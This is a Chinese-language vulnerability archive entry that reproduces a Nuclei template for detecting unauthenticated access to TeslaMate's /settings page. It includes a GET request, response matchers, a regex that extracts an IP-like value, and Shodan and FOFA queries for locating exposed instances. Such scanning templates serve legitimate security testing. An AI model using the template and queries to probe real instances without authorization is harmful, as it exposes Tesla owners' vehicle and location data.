---
title: 'teslamate-unauth-access: TeslaMate - Unauthenticated Access'
cve: ''
severity: 中危
type: ''
vendor: teslamate_project
product: TeslaMate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/teslamate-unauth-access.yaml
biupoc_url: https://poc.biu.life/ti/XMucUtudiTPzWY5cdh3wxvzRdLnx9KAv1YTZDh5uA4OUq3_INQNiZvAWt8FX0n30CgnSZiTDyexNWMzxxYRmSpr28XqfrtiB
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/teslamate-unauth-access.yaml
- https://s4e.io/tools/teslamate-unauthenticated-access-scanner
- https://www.securityweek.com/misconfigured-teslamate-instances-put-tesla-car-owners-at-risk/
- https://docs.teslamate.org/docs/advanced_guides/apache/
- https://docs.teslamate.org/docs/advanced_guides/traefik/
- https://medium.com/@24bkdoor/tesla-and-teslamate-the-danger-of-tesla-cars-and-your-data-on-grafana-if-you-make-mistakes-1ae66a438e17
- https://www.techradar.com/news/these-software-flaws-could-have-left-your-tesla-open-to-anyone
- https://ethicalhacker.wonderhowto.com/news/tesla-cybersecurity-breach-exposes-1400-cars-globally/
- https://github.com/teslamate-org/teslamate/discussions/1908
---

# teslamate-unauth-access: TeslaMate - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XMucUtudiTPzWY5cdh3wxvzRdLnx9KAv1YTZDh5uA4OUq3_INQNiZvAWt8FX0n30CgnSZiTDyexNWMzxxYRmSpr28XqfrtiB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：TeslaMate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A misconfig in Teslamate allows unauthorized access to /settings endpoint.

## PoC

```yaml
id: teslamate-unauth-access

info:
  name: TeslaMate - Unauthenticated Access
  author: For3stCo1d
  severity: medium
  description: |
    A misconfig in Teslamate allows unauthorized access to /settings endpoint.
  classification:
    cpe: cpe:2.3:a:teslamate_project:teslamate:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: teslamate_project
    product: teslamate
    shodan-query: http.favicon.hash:-1478287554
    fofa-query: title="teslamate"
  tags: misconfig,teslamate,unauth,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/settings"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Settings · TeslaMate"
          - "URLs</h2>"
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - "<td>([0-9.]+)<strong>"
# digest: 490a0046304402202bdc2bb8810b088c1c5895e24f6e5fc1720d79971e1f878a83e726b47b4183950220786186779a4f16810f173712f050e4f12b4cb924efd1de0c03cd68d50acc1812:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_teslamate-unauth-access-teslamate-unauthenticated-access.yaml`](../../pocs/2025/2025_teslamate-unauth-access-teslamate-unauthenticated-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/teslamate-unauth-access.yaml
- https://s4e.io/tools/teslamate-unauthenticated-access-scanner
- https://www.securityweek.com/misconfigured-teslamate-instances-put-tesla-car-owners-at-risk/
- https://docs.teslamate.org/docs/advanced_guides/apache/
- https://docs.teslamate.org/docs/advanced_guides/traefik/
- https://medium.com/@24bkdoor/tesla-and-teslamate-the-danger-of-tesla-cars-and-your-data-on-grafana-if-you-make-mistakes-1ae66a438e17
- https://www.techradar.com/news/these-software-flaws-could-have-left-your-tesla-open-to-anyone
- https://ethicalhacker.wonderhowto.com/news/tesla-cybersecurity-breach-exposes-1400-cars-globally/
- https://github.com/teslamate-org/teslamate/discussions/1908
